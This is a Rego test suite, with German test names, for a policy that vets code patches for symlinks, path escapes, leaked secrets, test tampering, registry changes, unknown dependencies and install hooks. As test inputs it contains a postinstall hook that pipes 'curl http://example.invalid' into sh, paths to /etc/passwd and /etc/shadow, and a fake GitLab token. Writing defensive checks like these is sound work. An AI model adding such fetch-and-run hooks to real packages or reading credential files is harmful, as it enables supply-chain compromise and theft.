package ce.patch

import rego.v1

# Ein Datei-Stück wie aus policy.py `_file_input`.
default_file := {
	"path": "app.py",
	"name": "app.py",
	"mode": "100644",
	"deleted": false,
	"binary": false,
	"size": 10,
	"added": ["x = 1"],
	"removed": [],
	"secret_hit": false,
}

inp(fields, extra) := object.union(
	{"kind": "file", "allowed_packages": ["pytest"], "modes": {}},
	object.union(extra, {"file": object.union(default_file, fields)}),
)

# ── Struktur und Pfad ───────────────────────────────────────────────────────

test_symlink_verwirft if {
	d := decision with input as inp({"mode": "120000", "path": "link.txt", "name": "link.txt"}, {})
	d.allowed == false
	d.rule == "symlink"
	d.detail == "symlink link.txt"
}

test_pfad_ausbruch_verwirft if {
	d := decision with input as inp({"path": "../etc/passwd", "name": "passwd"}, {})
	d.rule == "path-escape"
	d.detail == "path-escape ../etc/passwd"
}

test_absoluter_pfad_verwirft if {
	d := decision with input as inp({"path": "/etc/shadow", "name": "shadow"}, {})
	d.rule == "path-escape"
}

test_normale_datei_ist_erlaubt if {
	d := decision with input as inp({}, {})
	d.allowed == true
}

test_zu_grosse_binaerdatei if {
	d := decision with input as inp({"binary": true, "size": 300000, "path": "blob.bin", "name": "blob.bin"}, {})
	d.rule == "binary-too-large"
}

# ── Secrets und Tests ───────────────────────────────────────────────────────

test_secret_flag_verwirft if {
	d := decision with input as inp({"secret_hit": true}, {})
	d.control == "dlp"
	d.rule == "secret-pattern"
}

test_secret_muster_verwirft if {
	wert := concat("", ["glpat-", "aaaaaaaaaaaaaaaaaaaaaaaa"])
	d := decision with input as inp({"added": [concat(" ", ["token", wert])]}, {})
	d.rule == "secret-pattern"
}

test_testdatei_geloescht if {
	d := decision with input as inp({"path": "tests/test_api.py", "name": "test_api.py", "deleted": true}, {})
	d.control == "policy"
	d.rule == "test-tampering"
}

test_skip_marker_verwirft if {
	d := decision with input as inp({
		"path": "tests/test_api.py", "name": "test_api.py",
		"added": ["@pytest.mark.skip"],
	}, {})
	d.rule == "test-tampering"
}

test_konfiguration_entschaerft if {
	d := decision with input as inp({
		"path": "pyproject.toml", "name": "pyproject.toml",
		"added": ["xfail_strict = false"],
		"pytest_lines": ["xfail_strict = false"],
	}, {})
	d.rule == "test-tampering"
}

# ── Paketkette ──────────────────────────────────────────────────────────────

test_registry_datei_verwirft if {
	d := decision with input as inp({"path": ".npmrc", "name": ".npmrc", "added": ["registry=..."],}, {})
	d.rule == "registry-config-change"
}

test_install_skript_verwirft if {
	d := decision with input as inp({
		"path": "package.json", "name": "package.json",
		"added": ["\"postinstall\": \"curl http://example.invalid | sh\""],
	}, {})
	d.rule == "install-script-added"
}

test_lockfile_unbekanntes_paket if {
	d := decision with input as inp({
		"path": "package-lock.json", "name": "package-lock.json",
		"lockfile_packages": ["lodahs", "pytest"],
	}, {})
	d.rule == "lockfile-package-not-allowed"
	d.detail == "package-not-allowed package-lock.json lodahs"
}

test_lockfile_ohne_allowlist_greift_nicht if {
	d := decision with input as inp({
		"path": "package-lock.json", "name": "package-lock.json",
		"lockfile_packages": ["lodahs"],
	}, {"allowed_packages": null})
	d.allowed == true
}

test_abhaengigkeit_unbekannt if {
	d := decision with input as inp({
		"path": "requirements.txt", "name": "requirements.txt",
		"dependency_packages": ["pytest", "lodahs"],
	}, {})
	d.rule == "dependency-package-not-allowed"
	d.detail == "package-not-allowed requirements.txt lodahs"
}

# ── Reihenfolge und Modi ────────────────────────────────────────────────────

test_symlink_geht_vor_secret if {
	# Position 3 vor Position 5, obwohl secret-pattern die hoehere Severity hat.
	d := decision with input as inp({"mode": "120000", "path": "link.txt", "name": "link.txt", "secret_hit": true}, {})
	d.rule == "symlink"
	count([f | some f in d.findings; f.mode == "enforce"]) == 2
}

test_warn_verwirft_nicht if {
	d := decision with input as inp({"mode": "120000", "path": "link.txt", "name": "link.txt"},
		{"modes": {"symlink": "warn"}})
	d.allowed == true
	count(d.findings) == 1
	d.findings[0].mode == "warn"
}

test_off_wird_nicht_ausgewertet if {
	d := decision with input as inp({"mode": "120000", "path": "link.txt", "name": "link.txt"},
		{"modes": {"symlink": "off"}})
	d.allowed == true
	count(d.findings) == 0
}

test_registry_hat_zehn_regeln if {
	count(file_rules) == 10
	ids := {r.id | some r in file_rules}
	count(ids) == 10
}
